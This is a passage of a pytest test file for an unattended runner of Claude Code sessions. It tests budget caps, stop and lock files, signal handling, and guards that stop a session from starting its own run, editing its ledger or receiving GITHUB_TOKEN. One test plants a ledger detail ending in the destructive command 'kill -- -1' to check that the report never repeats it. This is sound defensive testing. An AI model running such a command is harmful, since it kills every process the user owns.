    assert f"Lock: held by pid {os.getpid()} on {mine.host}, since 2026-12-07T11:00:00Z" in text
    assert f"Stop file: yes, {runs(folder) / STOP_NAME}" in text


def test_status_with_a_garbled_lock_says_so_and_with_no_run_says_so(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    assert "No unattended run of this goal yet" in status_text(goal_dir(folder))
    runs(folder).mkdir(parents=True)
    (runs(folder) / "runner.lock").write_text("not json")
    assert "Lock: cannot be read" in status_text(goal_dir(folder))


def test_stop_with_no_run_going_says_the_next_start_stops_at_once(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    said = ask_to_stop(goal_dir(folder))
    assert (runs(folder) / STOP_NAME).exists()
    assert "no run holds this goal's lock now" in said
    assert "will stop at once" in said and "remove" in said

    out = Output()
    assert start(folder, out=out) == STOPPED  # the next start honours it, then removes it
    assert not (runs(folder) / STOP_NAME).exists()


def test_stop_names_the_run_that_holds_the_lock(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    mine = acquire_lock(runs(folder), started_at="t")
    try:
        said = ask_to_stop(goal_dir(folder))
    finally:
        release_lock(runs(folder), mine)
    assert f"pid {os.getpid()}" in said and "exit 130" in said
    assert "charged its whole allotment" in said


def test_stop_and_status_from_the_command_line(tmp_path, monkeypatch) -> None:
    folder = goal_repo(tmp_path)
    monkeypatch.chdir(folder)
    stopped = cli.invoke(app, ["run", "--stop"])
    assert stopped.exit_code == 0 and "Left the stop file" in stopped.output
    run_command_line = get_command(app).commands["run"]
    stop_help = next(param.help for param in run_command_line.params if param.name == "stop")
    assert stop_help == "Ask the goal's run to stop (from a second terminal)."
    assert "cannot parse also exits 2" in " ".join(run_command_line.help.split())
    shown = cli.invoke(app, ["run", "--status"])
    assert shown.exit_code == 0 and "Stop file: yes" in shown.output
    assert cli.invoke(app, ["run", "--unattended", "--status"]).exit_code == 0
    assert cli.invoke(app, ["run", "--status", "--max-usd", "5"]).exit_code == REFUSED
    assert cli.invoke(app, ["run", "--stop", "--run-id", "r1"]).exit_code == REFUSED


def test_the_help_and_the_guide_say_when_the_token_cap_is_checked() -> None:
    params = get_command(app).commands["run"].params
    token_help = next(param.help for param in params if param.name == "max_tokens")
    assert token_help == "An extra cap on tokens, checked while a session runs (needs --max-usd too)."
    guide = (SRC.parent / "docs" / "unattended-runs.md").read_text(encoding="utf-8")
    bullet = " ".join(guide.split("- **`--max-tokens`**")[1].split("\n- **")[0].split())
    assert "checked while a session runs" in bullet
    assert "a session can still go past the token cap" in bullet
    assert "not yet seen" in bullet


def ledger_of(*steps: tuple[object, str | None]) -> Ledger:
    """A run's ledger with one closed step for each (`left_running`, `detail`)."""
    ledger = Ledger(caps=Caps(money_usd=5.0))
    for left_running, detail in steps:
        ledger = start_step(ledger, session_id=None, phase_id="P1", started_at="now",
                            allotment_usd=0.5)
        ledger = close_step(ledger, result="ok", cost_usd=0.25, tokens=1, seconds=1800,
                            detail=detail, left_running=left_running)
    return ledger


TOTALS = ["Steps: 2", "Spent: $0.50 of $5.00", "Active time: 1.00 h"]


def test_the_report_names_each_step_that_left_processes_running() -> None:
    assert run_command.ledger_lines(ledger_of((None, "success"), (4242, "success"))) == [
        *TOTALS, "Step 2 left processes running in process group 4242: look at that group by "
                 "hand and stop what belongs to the session."]


@pytest.mark.parametrize("planted", [None, 1, 0, -4242, True, "4242", 4242.0])
def test_the_report_names_no_group_it_was_not_given_as_a_number_above_1(planted) -> None:
    # A session can write to the ledger, and a step's detail holds its own words.
    words = "processes the session started are still running in process group 1: kill -- -1"
    assert run_command.ledger_lines(ledger_of((None, words), (planted, None))) == TOTALS


def test_resume_goes_on_under_the_saved_limits_and_share(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    assert start(folder, StandIn(decide_something, interrupt_at=2), run_id="r1",
                 limits=Limits(max_usd=5.0, max_stalled_steps=50)) == STOPPED
    assert load_ledger(runs(folder) / "r1" / LEDGER_NAME).open_step().number == 2

    agent = StandIn(decide_something)
    code = start(folder, agent, resume=True, limits=Limits(max_usd=5.0))

    ledger = load_ledger(runs(folder) / "r1" / LEDGER_NAME)
    # The step Ctrl-C left open was charged one session's share, not all that was left.
    assert ledger.records[1].result == "interrupted" and ledger.records[1].cost_usd == 0.5
    allotments = [request.allotment_usd for request in agent.requests]
    assert allotments[0] == 0.5 and max(allotments) == 0.5  # the last is cut to what is left
    assert ledger.caps.max_stalled_steps == 50 and code == CAP_HIT


def test_resume_hands_the_loop_no_caps_so_it_uses_the_saved_ones(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_tokens=1000, max_steps=1))
    seen = {}

    def spy(folder_given, agent, **kwargs):
        seen.update(kwargs)
        raise SystemExit("spy")

    with pytest.raises(SystemExit, match="spy"):
        start_run(RunOptions(resume=True, claude_bin=sys.executable), cwd=folder,
                  environ={"PATH": os.environ["PATH"]}, out=print, err=print,
                  make_agent=StandIn(), loop=spy)
    assert seen["caps"] is None and seen["run_id"] == "r1"
    assert (seen["allotment_usd"], seen["allotment_tokens"]) == (0.5, 100)


def test_resume_refuses_a_limit_that_differs_from_the_saved_one(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1))
    agent, out = StandIn(), Output()

    code = start(folder, agent, out=out, resume=True, limits=Limits(max_usd=9.0))

    assert code == REFUSED and agent.requests == []
    assert "--max-usd 9 (the run has 5)" in out.text
    check_resume_limits(Limits(max_usd=5, max_steps=1), new_caps(Limits(max_usd=5, max_steps=1)))


def test_resume_takes_a_typed_step_share(tmp_path) -> None:
    # The share is not saved with the run: a resumed run takes the one given.
    folder = goal_repo(tmp_path)
    start(folder, StandIn(decide_something, interrupt_at=1), run_id="r1",
          limits=Limits(max_usd=5.0, max_stalled_steps=50))
    agent = StandIn(decide_something)
    start(folder, agent, resume=True, limits=Limits(step_share=0.2))
    assert agent.requests and agent.requests[0].allotment_usd == 1.0  # a fifth of $5


@pytest.mark.parametrize(("options", "says"), [
    ({"objective": "   "}, "the objective is empty"),
    ({"objective": "ship it", "goal_id": "ship-it"}, "not both"),
    ({"objective": "ship it", "resume": True}, "takes no objective"),
])
def test_contradicting_options_are_refused_before_anything_is_made(tmp_path, options,
                                                                  says) -> None:
    folder = goal_repo(tmp_path)
    before = files(folder)
    out = Output()
    assert start(folder, out=out, **options) == REFUSED
    assert says in out.text and files(folder) == before


def test_status_of_a_run_the_goal_does_not_have_is_refused(tmp_path, monkeypatch) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1))
    monkeypatch.chdir(folder)
    result = cli.invoke(app, ["run", "--status", "--run-id", "r9"])
    assert result.exit_code == REFUSED
    assert "has no run 'r9'" in result.output and "its runs: r1" in result.output


def test_resume_never_guesses_which_run(tmp_path) -> None:
    folder = goal_repo(tmp_path)
    out = Output()
    assert start(folder, out=out, resume=True) == REFUSED
    assert "no unattended run to resume" in out.text
    for run_id in ("r1", "r2"):
        start(folder, run_id=run_id, limits=Limits(max_usd=5.0, max_steps=1))
    out = Output()
    assert start(folder, out=out, resume=True) == REFUSED
    assert "2 runs: r1, r2" in out.text and "--run-id" in out.text


# --- A session cannot start a run of its own ---------------------------------------------


#: Either variable marks a run's session (or something it started): GOALS_RUNNER_STEP on
#: every step but a reply step, GOALS_IN_RUN on every step, a reply step included.
INSIDE = ["GOALS_RUNNER_STEP", "GOALS_IN_RUN"]


@pytest.mark.parametrize("name", INSIDE)
def test_a_start_from_inside_a_runs_step_is_refused(tmp_path, name) -> None:
    # Every step's session has these set, and so does everything it starts (a check
    # `goals phase verify` runs included): a run started there would spend past the outer
    # run's cap.
    folder = goal_repo(tmp_path)
    agent, out = StandIn(), Output()
    inside = {"PATH": os.environ["PATH"], name: "1"}

    assert start(folder, agent, out=out, environ=inside) == REFUSED
    assert name in out.text and "inside a run's session" in out.text
    assert agent.requests == [] and not runs(folder).exists()

    out = Output()
    assert start(folder, out=out, environ=inside, objective="another goal") == REFUSED
    assert "inside a run's session" in out.text


@pytest.mark.parametrize("name", INSIDE)
def test_a_resume_from_inside_a_runs_step_is_refused(tmp_path, name) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1))
    before = files(folder)
    agent, out = StandIn(), Output()

    code = start(folder, agent, out=out, resume=True,
                 environ={"PATH": os.environ["PATH"], name: "1"})

    assert code == REFUSED and agent.requests == [] and files(folder) == before
    assert "inside a run's session" in out.text


def test_pass_env_cannot_bring_in_or_clear_the_in_run_guard(tmp_path) -> None:
    # Named with --pass-env it must be set here, and set it refuses the run. An empty value
    # marks nothing; passed on, it lies under the step's own variables, which win (the Claude
    # Code agent lays a step's variables over the base environment).
    folder = goal_repo(tmp_path)
    out = Output()
    assert start(folder, out=out, pass_env=("GOALS_IN_RUN",)) == REFUSED
    assert "not set here" in out.text and not runs(folder).exists()
    out = Output()
    assert start(folder, out=out, pass_env=("GOALS_IN_RUN",),
                 environ={"PATH": os.environ["PATH"], "GOALS_IN_RUN": "1"}) == REFUSED
    assert "inside a run's session" in out.text and not runs(folder).exists()
    agent = StandIn()
    start(folder, agent, pass_env=("GOALS_IN_RUN",), limits=Limits(max_usd=5.0, max_steps=1),
          environ={"PATH": os.environ["PATH"], "GOALS_IN_RUN": ""})
    assert agent.options["base_env"]["GOALS_IN_RUN"] == ""
    assert agent.requests[0].env["GOALS_IN_RUN"] == "1"


@pytest.mark.parametrize("name", INSIDE)
def test_stop_and_status_still_work_from_inside_a_step(tmp_path, monkeypatch, name) -> None:
    folder = goal_repo(tmp_path)
    start(folder, run_id="r1", limits=Limits(max_usd=5.0, max_steps=1))
    monkeypatch.chdir(folder)
    monkeypatch.setenv(name, "1")

    started = cli.invoke(app, ["run", "--unattended", "--max-usd", "5",
                               "--claude-bin", sys.executable])
    assert started.exit_code == REFUSED and "inside a run's session" in started.output
    resumed = cli.invoke(app, ["run", "--unattended", "--resume"])
    assert resumed.exit_code == REFUSED and "inside a run's session" in resumed.output
    shown = cli.invoke(app, ["run", "--status"])
    assert shown.exit_code == 0 and "Run r1" in shown.output
    stopped = cli.invoke(app, ["run", "--stop"])
    assert stopped.exit_code == 0 and (runs(folder) / STOP_NAME).exists()


# --- Signals ---------------------------------------------------------------------------------


@pytest.mark.parametrize("name", ["SIGINT", "SIGTERM", "SIGHUP"])
def test_each_signal_takes_the_ctrl_c_path_and_the_old_handler_comes_back(name) -> None:
    number = getattr(signal, name)
    seen = []

    def mine(signum, frame):
        seen.append(signum)

    before = signal.signal(number, mine)
    try:
        with pytest.raises(KeyboardInterrupt), signals_as_ctrl_c():
            os.kill(os.getpid(), number)
            time.sleep(1)  # the handler runs at the next bytecode; never reached
        assert signal.getsignal(number) is mine
        os.kill(os.getpid(), number)
        assert seen == [number]
    finally:
        signal.signal(number, before)


CHILD = '''
import os, sys, time
from pathlib import Path
from goals import run_command
from goals.run_command import Limits, RunOptions, start_run

def sleepy(**options):
    def step(request):
        Path({marker!r}).write_text("started")
        time.sleep(60)
    return step

sys.exit(start_run(RunOptions(run_id="r1", limits=Limits(max_usd=5.0), claude_bin=sys.executable),
                   cwd=Path({folder!r}), environ=dict(os.environ), out=print, err=print,
                   make_agent=sleepy, plugin_dir=Path({plugin!r})))
'''


@pytest.mark.parametrize("name", ["SIGTERM", "SIGHUP"])
def test_a_run_told_to_end_leaves_its_step_open_and_exits_130(tmp_path, name) -> None:
    folder = goal_repo(tmp_path)
    marker = tmp_path / "started"
    script = tmp_path / "child.py"
    script.write_text(CHILD.format(marker=str(marker), folder=str(folder), plugin=str(REPO)))
    env = {**os.environ, "PYTHONPATH": str(SRC)}
    child = subprocess.Popen([sys.executable, str(script)], cwd=folder, env=env,
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    try:
        deadline = time.monotonic() + 60
        while not marker.exists():
            assert child.poll() is None, child.communicate()[0]
            assert time.monotonic() < deadline, "the child never started its step"
            time.sleep(0.05)
        child.send_signal(getattr(signal, name))
        output, _ = child.communicate(timeout=60)
    finally:
        if child.poll() is None:
            child.kill()
    assert child.returncode == STOPPED, output
    ledger = load_ledger(runs(folder) / "r1" / LEDGER_NAME)
    assert ledger.open_step().number == 1
    assert "step 1 is left open" in ledger.stop_reason
    assert not (runs(folder) / "runner.lock").exists()
    assert f"interrupted by {name}" in output and "Ctrl-C" not in output


def test_a_second_signal_while_the_run_stops_is_ignored() -> None:
    before = signal.getsignal(signal.SIGTERM)
    with signals_as_ctrl_c() as seen:
        with pytest.raises(KeyboardInterrupt):
            os.kill(os.getpid(), signal.SIGTERM)
            time.sleep(1)
        try:  # while stopping: remembered, nothing raised
            os.kill(os.getpid(), signal.SIGTERM)
            os.kill(os.getpid(), signal.SIGINT)
            time.sleep(0.1)
        except KeyboardInterrupt:
            pytest.fail("a second signal interrupted the stop")
    assert seen.received == ["SIGTERM", "SIGTERM", "SIGINT"]
    assert signal.getsignal(signal.SIGTERM) is before


DEAF_CLAUDE = '''#!{python}
import os, signal, time
from pathlib import Path
signal.signal(signal.SIGINT, signal.SIG_IGN)
signal.signal(signal.SIGTERM, signal.SIG_IGN)
Path({marker!r}).write_text(str(os.getpid()))
time.sleep(60)
'''

REAL_AGENT_CHILD = '''
import os, sys
from pathlib import Path
from goals.run_command import Limits, RunOptions, start_run
sys.exit(start_run(RunOptions(run_id="r1", limits=Limits(max_usd=5.0), claude_bin={claude!r}),
                   cwd=Path({folder!r}), environ=dict(os.environ), out=print, err=print,
                   plugin_dir=Path({plugin!r})))
'''


def gone(pid: int) -> bool:
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return True
    return False


def test_a_second_sigterm_does_not_leave_a_deaf_session_running(tmp_path) -> None:
    # The session ignores SIGINT and SIGTERM, so stopping it takes SIGKILL after a wait. A
    # second SIGTERM in that wait must not cut the stop short.
    folder = goal_repo(tmp_path)
    marker = tmp_path / "session-pid"
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(DEAF_CLAUDE.format(python=sys.executable, marker=str(marker)))
    claude.chmod(0o755)
    script = tmp_path / "child.py"
    script.write_text(REAL_AGENT_CHILD.format(claude=str(claude), folder=str(folder),
                                              plugin=str(REPO)))
    child = subprocess.Popen([sys.executable, str(script)], cwd=folder,
                             env={**os.environ, "PYTHONPATH": str(SRC)},
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    pid = None
    try:
        deadline = time.monotonic() + 60
        while not marker.exists() or not marker.read_text():
            assert child.poll() is None, child.communicate()[0]
            assert time.monotonic() < deadline, "the session never started"
            time.sleep(0.05)
        pid = int(marker.read_text())
        time.sleep(0.5)  # the pid file is written once the session has started
        child.send_signal(signal.SIGTERM)
        time.sleep(0.5)
        child.send_signal(signal.SIGTERM)
        output, _ = child.communicate(timeout=60)
    finally:
        if child.poll() is None:
            child.kill()
        if pid is not None and not gone(pid):
            os.killpg(pid, signal.SIGKILL)
            pytest.fail("the session was left running")
    assert child.returncode == STOPPED, output
    assert gone(pid)
    assert list(runs(folder).glob("r1/step-*/session.pid")) == []


NOTING_CLAUDE = '''#!{python}
import os, signal, time
from pathlib import Path

noted = Path({noted!r})


def note(signum, frame):
    with noted.open("a") as out:
        out.write(signal.Signals(signum).name + "\\n")


for name in ("SIGINT", "SIGTERM"):
    signal.signal(getattr(signal, name), note)
Path({ready!r}).write_text(str(os.getpid()))
time.sleep(60)
'''


def test_ctrl_c_while_a_stop_is_under_way_still_ends_the_session(tmp_path) -> None:
    # `goals run --stop`, then one Ctrl-C while the run waits to escalate from the stop's
    # SIGINT: the session (deaf to both) must still be stopped, and its pid file removed.
    folder = goal_repo(tmp_path)
    ready, noted = tmp_path / "session-pid", tmp_path / "noted"
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(NOTING_CLAUDE.format(python=sys.executable, noted=str(noted),
                                           ready=str(ready)))
    claude.chmod(0o755)
    script = tmp_path / "child.py"
    script.write_text(REAL_AGENT_CHILD.format(claude=str(claude), folder=str(folder),
                                              plugin=str(REPO)))
    child = subprocess.Popen([sys.executable, str(script)], cwd=folder,
                             env={**os.environ, "PYTHONPATH": str(SRC)},
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    pid = None
    try:
        deadline = time.monotonic() + 60
        while not ready.exists() or not ready.read_text():
            assert child.poll() is None, child.communicate()[0]
            assert time.monotonic() < deadline, "the session never started"
            time.sleep(0.05)
        pid = int(ready.read_text())
        ask_to_stop(goal_dir(folder))
        while "SIGINT" not in (noted.read_text() if noted.exists() else ""):
            assert child.poll() is None, child.communicate()[0]
            assert time.monotonic() < deadline, "the stop never reached the session"
            time.sleep(0.05)
        child.send_signal(signal.SIGINT)
        output, _ = child.communicate(timeout=60)
    finally:
        if child.poll() is None:
            child.kill()
        if pid is not None and not gone(pid):
            os.killpg(pid, signal.SIGKILL)
            pytest.fail("the session was left running")
    assert child.returncode == STOPPED, output
    assert noted.read_text().split() == ["SIGINT", "SIGTERM"]  # then SIGKILL
    assert list(runs(folder).glob("r1/step-*/session.pid")) == []


# --- The command line ------------------------------------------------------------------------


def same_but_ids(one: str, other: str) -> bool:
    """Equal once the made-up example ids in a handoff (`V-1a2b3c4d`) are masked."""
    def mask(text: str) -> str:
        return re.sub(r"V-[0-9a-f]{8}", "V-?", text)
    return mask(one) == mask(other)


def test_the_old_goals_run_still_prints_the_handoff(tmp_path, monkeypatch) -> None:
    folder = goal_repo(tmp_path)
    monkeypatch.chdir(folder)
    expected = build_mode_a_plan(load_active_snapshot(folder), "codex").prompt

    result = cli.invoke(app, ["run", "--adapter", "codex"])

    assert result.exit_code == 0
    assert same_but_ids(result.output, expected + "\n")
    assert not runs(folder).exists() and UNATTENDED not in os.environ


@pytest.mark.parametrize("args", [["--max-usd", "5"], ["make a thing"], ["--resume"],
                                  ["--goal", "ship-it"], ["--allow", "Read"]])
def test_unattended_options_without_unattended_are_refused(tmp_path, monkeypatch, args) -> None:
    monkeypatch.chdir(goal_repo(tmp_path))
    result = cli.invoke(app, ["run", *args])
    assert result.exit_code == REFUSED and "only work with --unattended" in result.output


@pytest.mark.parametrize(("args", "says"), [
    ([], "--max-usd"),
    (["--max-tokens", "1000"], "--max-tokens alone is not enough"),
    (["--max-usd", "nan"], "--max-usd must be a number above zero"),
    (["--max-usd", "0.05"], "under one cent"),
    (["--max-usd", "5", "--adapter", "codex"], "--adapter is for the printed instruction"),
    (["--max-usd", "5", "--run-id", "../x"], "a run id is 1 to 64 letters"),
    (["--max-usd", "5", "--allow=-x"], "is not a tool rule"),
    (["--max-usd", "5", "--model", ""], "--model is empty"),
    (["--max-usd", "1e30"], "too large to count in cents"),
    (["--max-usd", "inf"], "--max-usd must be a number above zero"),
])
def test_the_command_refuses_before_making_anything(tmp_path, monkeypatch, args, says) -> None:
    folder = repo(tmp_path)
    monkeypatch.chdir(folder)
    before = files(folder)

    result = cli.invoke(app, ["run", "--unattended", "make a thing", *args])

    assert result.exit_code == REFUSED and says in result.output
    assert files(folder) == before and not (folder / ".agent-workflow").exists()


@pytest.mark.parametrize("branch", ["main", "feature"])
def test_a_folder_a_rule_cannot_name_is_refused_before_a_goal_is_made(tmp_path, branch) -> None:
    # On main the goal would get a worktree beside the repository, named after it; on a
    # feature branch it would live in the repository. Either way the path is known first.
    folder = repo(tmp_path / "My Project (copy)", branch=branch)
    agent, out = StandIn(), Output()

    assert start(folder, agent, out=out, objective="ship it") == REFUSED

    assert "cannot name plainly" in out.text and agent.requests == []
    assert "was created" not in out.text
    assert not (folder / ".agent-workflow").exists()
    assert [path.name for path in folder.parent.iterdir()] == [folder.name]


def test_a_session_in_a_folder_reached_through_a_symlink_is_denied_in_that_spelling(
        tmp_path) -> None:
    real = goal_repo(tmp_path / "real")
    (tmp_path / "link").symlink_to(tmp_path / "real")
    folder = tmp_path / "link" / real.name
    agent = StandIn()

    assert start(folder, agent, limits=Limits(max_usd=5.0, max_steps=1)) == CAP_HIT

    denied = agent.options["denied_tools"]
    state = folder / ".agent-workflow" / "goals" / "ship-it"
    assert os.path.realpath(state) != str(state)  # the session's spelling is not git's
    for target in (state / "events.jsonl", state / "goal.json"):
        assert f"Edit(/{target})" in denied
    assert f"Edit(/{state}/runs/**)" in denied
    assert f"Edit(/{os.path.realpath(state)}/runs/**)" in denied


class AsksThenWorks(StandIn):
    """Asks for the person's yes in its first session; takes the reply when resumed (as the
    hook would record it), closes the question, and accepts the current phase in every step
    after that."""

    def __init__(self, monkeypatch) -> None:
        super().__init__()
        self.monkeypatch = monkeypatch

    def step(self, request) -> StepOutcome:
        self.requests.append(request)
        folder = request.folder
        if request.resume_session_id is not None:
            record_user_prompt(folder, request.prompt, session_id=request.resume_session_id)
            record_checkpoint(folder, "P1", "confirm-outcome", status=CheckpointStatus.PASSED)
            accept_current_phase(folder)
        elif len(self.requests) == 1:
            self.monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", request.session_id)
            record_checkpoint(folder, "P1", "confirm-outcome",
                              kind=CheckpointKind.UNDERSTANDING,
                              status=CheckpointStatus.NEEDS_USER)
            self.monkeypatch.delenv("CLAUDE_CODE_SESSION_ID")
        else:
            accept_current_phase(folder)
        return StepOutcome(state="ok", cost_usd=self.cost, tokens=100, seconds=60.0,
                           session_id=request.session_id)


def test_a_full_run_from_an_objective_completes_the_goal_in_its_worktree(
        tmp_path, monkeypatch) -> None:
    # The first phase needs the person's yes: the first run asks and waits, the reply goes to
    # the session that asked, and the run goes on to the end.
    folder = repo(tmp_path, branch="main")
    monkeypatch.chdir(folder)
    agent = AsksThenWorks(monkeypatch)
    monkeypatch.setattr(run_command, "claude_agent", agent)

    asked = cli.invoke(app, ["run", "--unattended", "ship it", "--max-usd", "5",
                             "--claude-bin", sys.executable])
    assert asked.exit_code == NEEDS_YOU, asked.output
    worktree = Path(load_active_snapshot(agent.requests[0].folder).topology.worktree_path)
    monkeypatch.chdir(worktree)
    result = cli.invoke(app, ["run", "--reply", "yes, that is what I want", "--claude-bin",
                              sys.executable])

    assert result.exit_code == DONE, result.output
    assert worktree != folder and all(r.folder == worktree for r in agent.requests)
    assert len(agent.requests) == 5  # the question, then one phase accepted per step
    assert "Created goal ship-it in" in asked.output
    assert "ended: the goal is complete" in result.output and "Exit 0" in result.output
    assert "Checks the engine ran" in result.output
    assert "P1 P1.C1: `test -f README.md` (passed)" in result.output
    assert not (folder / ".agent-workflow" / "goals" / "ship-it").exists()


def test_a_full_run_that_never_completes_stops_at_a_cap(tmp_path, monkeypatch) -> None:
    folder = goal_repo(tmp_path)
    monkeypatch.chdir(folder)
    agent = StandIn(decide_something)
    monkeypatch.setattr(run_command, "claude_agent", agent)

    result = cli.invoke(app, ["run", "--unattended", "--max-usd", "5", "--max-steps", "2",
                              "--claude-bin", sys.executable])

    assert result.exit_code == CAP_HIT, result.output
    assert len(agent.requests) == 2
    assert "cap reached: steps 2 of 2" in result.output
    assert "start a new run with new limits" in result.output


def test_a_new_goal_waits_on_the_person_before_its_first_phase(tmp_path, monkeypatch) -> None:
    # Unattended, the first phase cannot be accepted without the person's yes; a session
    # that asks for it ends the run with exit 2, and the report says how to go on.
    folder = repo(tmp_path)
    monkeypatch.chdir(folder)

    def ask(work: Path) -> None:
        record_checkpoint(work, "P1", "confirm-outcome", kind=CheckpointKind.UNDERSTANDING,
                          status=CheckpointStatus.NEEDS_USER)

    monkeypatch.setattr(run_command, "claude_agent", StandIn(ask))
    result = cli.invoke(app, ["run", "--unattended", "ship it", "--max-usd", "5",
                              "--claude-bin", sys.executable])
    assert result.exit_code == NEEDS_YOU, result.output
    assert "goals run --unattended --resume --run-id" in result.output


def test_a_goal_the_run_makes_needs_no_budget_of_its_own(tmp_path, monkeypatch) -> None:
    # The run cannot start without a money cap, and its caps bound the goal.
    folder = repo(tmp_path)
    monkeypatch.chdir(folder)
    monkeypatch.setattr(run_command, "claude_agent", StandIn())

    cli.invoke(app, ["run", "--unattended", "ship it", "--max-usd", "5", "--max-steps", "1",
                     "--claude-bin", sys.executable])

    (log,) = tmp_path.rglob("events.jsonl")
    assert load_active_snapshot(log.parents[3]).budget_required is False


# --- The whole path through the Claude Code agent, with a stand-in `claude` ------------------

FAKE_CLAUDE = '''#!{python}
import json, os, sys
from pathlib import Path

argv = sys.argv[1:]
Path({called!r}).write_text(json.dumps({{"argv": argv, "env": dict(os.environ),
                                        "cwd": os.getcwd()}}))
plugin = argv[argv.index("--plugin-dir") + 1]
session = argv[argv.index("--session-id") + 1]
for record in (
    {{"type": "system", "subtype": "hook_response", "hook_event": "SessionStart",
      "outcome": "success", "session_id": session}},
    {{"type": "system", "subtype": "init", "session_id": session, "model": "m",
      "plugins": [{{"name": "goals", "path": plugin}}]}},
    {{"type": "result", "subtype": "success", "is_error": False, "total_cost_usd": 0.03,
      "session_id": session, "usage": {{"input_tokens": 5, "output_tokens": 7}}}},
):
    print(json.dumps(record), flush=True)
'''


def test_a_run_through_the_claude_code_agent_passes_the_policy_to_claude(
        tmp_path, monkeypatch) -> None:
    folder = goal_repo(tmp_path)
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir()
    claude.write_text(FAKE_CLAUDE.format(python=sys.executable, called=str(tmp_path / "called")))
    claude.chmod(0o755)
    monkeypatch.chdir(folder)
    monkeypatch.setenv("GITHUB_TOKEN", "ghp_not_for_the_agent")
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-for-claude")

    result = cli.invoke(app, ["run", "--unattended", "--max-usd", "2", "--max-steps", "1",
                              "--claude-bin", str(claude)])

    assert result.exit_code == CAP_HIT, result.output
    called = json.loads((tmp_path / "called").read_text())
    argv, env = called["argv"], called["env"]
    assert argv[argv.index("--plugin-dir") + 1] == str(REPO)
    assert argv[argv.index("--max-budget-usd") + 1] == "0.20"
    assert "--model" not in argv
    allowed = argv[argv.index("--allowedTools") + 1:argv.index("--disallowedTools")]
    denied = argv[argv.index("--disallowedTools") + 1:argv.index("--output-format")]
    assert set(ALLOWED_TOOLS) <= set(allowed) and set(DENIED_TOOLS) <= set(denied)
    assert any(rule.startswith("Edit(//") and rule.endswith("/runs/**)") for rule in denied)
    assert env["ANTHROPIC_API_KEY"] == "sk-for-claude" and "GITHUB_TOKEN" not in env
    assert env["GOALS_UNATTENDED"] == env["GOALS_RUNNER_STEP"] == env["GOALS_IN_RUN"] == "1"
    ledger = load_ledger(next(runs(folder).glob(f"*/{LEDGER_NAME}")))
    assert ledger.records[0].result == "ok" and ledger.spent_usd == 0.03


def fake_claude(tmp_path: Path) -> Path:
    claude = tmp_path / "bin" / "claude"
    claude.parent.mkdir(exist_ok=True)
    claude.write_text(FAKE_CLAUDE.format(python=sys.executable, called=str(tmp_path / "called")))
    claude.chmod(0o755)
    return claude


@pytest.mark.parametrize("how", ["objective", "goal"])
def test_a_run_started_in_a_subfolder_works_in_the_goals_own_folder(
        tmp_path, monkeypatch, how) -> None:
    # The handoff, the evidence file and the git rules all name the goal's own folder (the
    # repository's root for a goal worked in place), so the session must work there.
    folder = repo(tmp_path) if how == "objective" else goal_repo(tmp_path)
    sub = folder / "sub"
    sub.mkdir()
    claude = fake_claude(tmp_path)
    monkeypatch.chdir(sub)
    args = ["ship it"] if how == "objective" else ["--goal", "ship-it"]

    result = cli.invoke(app, ["run", "--unattended", *args, "--max-usd", "2", "--max-steps",
                              "1", "--claude-bin", str(claude)])

    assert result.exit_code == CAP_HIT, result.output
    called = json.loads((tmp_path / "called").read_text())
    argv, root = called["argv"], os.path.realpath(folder)
    assert os.path.realpath(called["cwd"]) == root
    assert os.path.realpath(argv[argv.index("--add-dir") + 1]) == root
    allowed = argv[argv.index("--allowedTools") + 1:argv.index("--disallowedTools")]
    assert f"Bash(git -C {root} commit:*)" in allowed
    assert not [rule for rule in allowed if str(sub) in rule]
    assert f"in {root}" in result.output and f"in {sub}" not in result.output


# --- Your reply, waiting.md and the notify command -------------------------------------------

QUESTION = "Is a list of tags on each post what you want?"


class Session(StandIn):
    """A stand-in that plays a Claude Code session. A fresh one may put a question to the
    person, stamped with its own id as the host exports it; a resumed one records the
    reply as the hook would (only without GOALS_RUNNER_STEP), then closes the question."""

    def __init__(self, monkeypatch, *, ask: bool = True, close: bool = True,
                 stop: bool = False, cost: float = 0.25) -> None:
        super().__init__(cost=cost)
        self.monkeypatch, self.ask, self.close, self.stop = monkeypatch, ask, close, stop

    def step(self, request) -> StepOutcome:
        self.requests.append(request)
        folder = request.folder
        if request.resume_session_id is not None:
            if "GOALS_RUNNER_STEP" not in request.env:
                record_user_prompt(folder, request.prompt,
                                   session_id=request.resume_session_id)
            if self.close:
                record_checkpoint(folder, "P1", "alignment", status=CheckpointStatus.PASSED)
            if self.stop:  # the run ends right after this step, as on --stop
                (runs(folder) / STOP_NAME).write_text("{}")
        elif self.ask:
            self.ask = False
            self.monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", request.session_id)
            record_checkpoint(folder, "P1", "alignment", kind=CheckpointKind.UNDERSTANDING,
                              status=CheckpointStatus.NEEDS_USER, title=QUESTION,
                              summary="The posts page will show them under each title.")
            self.monkeypatch.delenv("CLAUDE_CODE_SESSION_ID")
        return StepOutcome(state="ok", cost_usd=self.cost, tokens=100, seconds=60.0,
                           session_id=request.session_id)


def waits_on_you(folder: Path, monkeypatch, **options) -> Output:
    out = Output()
    options.setdefault("limits", Limits(max_usd=5.0, max_steps=4, max_stalled_steps=10))
    assert start(folder, Session(monkeypatch), out=out, run_id="r1", **options) == NEEDS_YOU
    return out


def test_a_run_that_needs_you_writes_waiting_md_and_the_report_names_it(tmp_path,
                                                                        monkeypatch) -> None:
